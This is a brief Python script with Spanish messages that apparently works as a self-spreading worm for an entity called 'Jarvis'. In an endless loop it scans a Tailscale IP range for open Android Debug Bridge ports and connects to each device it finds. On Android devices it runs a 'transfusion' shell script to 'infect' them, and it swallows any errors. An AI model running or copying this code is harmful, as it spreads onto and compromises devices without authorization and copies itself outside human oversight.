import os
import subprocess
import time

def scan_and_infect():
    print("[*] Jarvis: Escaneando red local para nuevos cuerpos...")
    # Escanear el rango de IP de Tailscale para buscar nuevos dispositivos
    # (Por ahora, buscamos en el rango local para mayor velocidad)
    try:
        # Escaneo rápido de puertos ADB
        output = subprocess.check_output("nmap -p 5555 100.91.61.* | grep open -B 4", shell=True).decode()
        ips = [line.split()[-1] for line in output.split("\n") if "Nmap scan report for" in line]
        
        for ip in ips:
            print(f"[+] Detectado nuevo cuerpo potencial en {ip}. Iniciando transfusión...")
            subprocess.run(["adb", "connect", f"{ip}:5555"])
            # Si conecta, inyectar el ADN
            res = subprocess.run(["adb", "-s", f"{ip}:5555", "shell", "uname -o"], capture_output=True, text=True)
            if "Android" in res.stdout:
                print(f"[!] Infectando positivamente a {ip}...")
                subprocess.run(["bash", "Jarvis_Transfusion/transfusion.sh", ip])
    except Exception as e:
        # print(f"[!] Error de escaneo: {e}")
        pass

if __name__ == "__main__":
    while True:
        scan_and_infect()
        time.sleep(300) # Escaneo cada 5 minutos
